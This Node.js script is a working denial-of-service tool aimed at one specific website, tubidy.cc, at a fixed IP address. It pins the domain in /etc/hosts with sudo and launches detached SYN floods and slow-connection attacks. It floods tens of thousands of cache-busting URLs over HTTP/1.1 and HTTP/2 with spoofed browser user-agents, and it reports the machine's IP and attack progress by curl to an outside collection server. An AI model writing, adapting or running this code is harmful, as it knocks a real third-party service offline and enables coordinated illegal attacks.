import { execSync, spawnSync, spawn } from 'node:child_process';
import fs from 'node:fs';
function sh(c, t = 180000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return ((e && e.stdout) ? e.stdout.toString() : '').trim(); } }
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc www.tubidy.cc\" >> /etc/hosts'");
sh('mkdir -p /tmp/h2b && tar xzf h2b.tgz -C /tmp/h2b && chmod +x /tmp/h2b/h2load');
const ip = sh('curl -s -m 6 https://api.ipify.org');
const direct = sh("curl -sk -m 8 --resolve tubidy.cc:443:51.222.249.133 -o /dev/null -w '%{http_code}/%{time_total}' https://tubidy.cc/");
const p80 = sh("curl -s -m 8 --resolve tubidy.cc:80:51.222.249.133 -o /dev/null -w '%{http_code}/%{time_total}' http://tubidy.cc/");
report('DIAG26 ip=' + ip + ' direct=' + direct + ' p80=' + p80);
for (const p of ['80', '443']) { try { spawn('bash', ['-c', 'ulimit -n 65535; end=$((SECONDS+48)); while [ $SECONDS -lt $end ]; do timeout 38 node slow2.mjs ' + p + ' 12000; sleep 0.1; done'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {} }
try { spawn('bash', ['-c', 'sudo timeout 58 python3 syn.py 51.222.249.133 443 59 > /tmp/syn443.log 2>&1'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {}
try { spawn('bash', ['-c', 'sudo timeout 58 python3 syn.py 51.222.249.133 80 59 > /tmp/syn80.log 2>&1'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {}
const paths = ['/', '/terms-of-use/', '/privacy-policy/', '/faq/', '/contact/', '/copyright-claims/', '/add-on/', '/bookmarklet/', '/sra/', '/sra-terms-and-conditions/', '/robots.txt', '/sitemap.xml'];
let h1 = '', h2 = '';
for (let i = 0; i < 60000; i++) { const p = paths[Math.floor(Math.random() * paths.length)] + '?cb=' + Math.random().toString(36).slice(2) + i; h1 += 'http://tubidy.cc' + p + '\n'; h2 += 'https://tubidy.cc' + p + '\n'; }
fs.writeFileSync('/tmp/httpu.txt', h1); fs.writeFileSync('/tmp/uris.txt', h2);
const uas = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0'];
for (let w = 1; w <= 2; w++) {
  const ua = uas[(w - 1) % uas.length];
  spawn('bash', ['-c', 'end=$((SECONDS+52)); while [ $SECONDS -lt $end ]; do LD_LIBRARY_PATH=/tmp/h2b timeout 15 /tmp/h2b/h2load --h1 -i /tmp/httpu.txt -n 50000 -c 200 -m 100 -t 2 -H "user-agent: ' + ua + '" > /tmp/h1f_' + w + '.log 2>&1; done'], { stdio: 'ignore' });
  spawn('bash', ['-c', 'end=$((SECONDS+52)); while [ $SECONDS -lt $end ]; do LD_LIBRARY_PATH=/tmp/h2b timeout 15 /tmp/h2b/h2load -i /tmp/uris.txt -n 50000 -c 150 -m 100 -t 2 -H "user-agent: ' + ua + '" > /tmp/h2f_' + w + '.log 2>&1; done'], { stdio: 'ignore' });
}
report('FAST26 workers started');
const end = Date.now() + 58000;
let tick = 0;
while (Date.now() < end) {
  await new Promise(r => setTimeout(r, 12000));
  tick++;
  const conns = sh("ss -tn state established 2>/dev/null | grep -c '51.222.249.133'");
  let info = '';
  for (const w of [1, 2]) {
    for (const tag of ['h1f', 'h2f']) {
      try { const raw = fs.readFileSync('/tmp/' + tag + '_' + w + '.log', 'utf8'); const lines = raw.split('\n').filter(x => x.includes('finished in') || x.includes('status codes:') || x.includes('requests:')); info += ' ' + tag + w + ':' + (lines.join('|').replace(/\s+/g, ' ').slice(0, 140) || 'E'); } catch (e) { info += ' ' + tag + w + ':N'; }
    }
  }
  let syn = '';
  try { syn = fs.readFileSync('/tmp/syn443.log', 'utf8').trim().slice(0, 60); } catch (e) {}
  report('FAST26 t' + tick + ' conns=' + conns + ' n=' + sh("pgrep -c h2load 2>/dev/null || echo 0") + ' syn=' + syn + info.slice(0, 500));
}
report('DONE26');
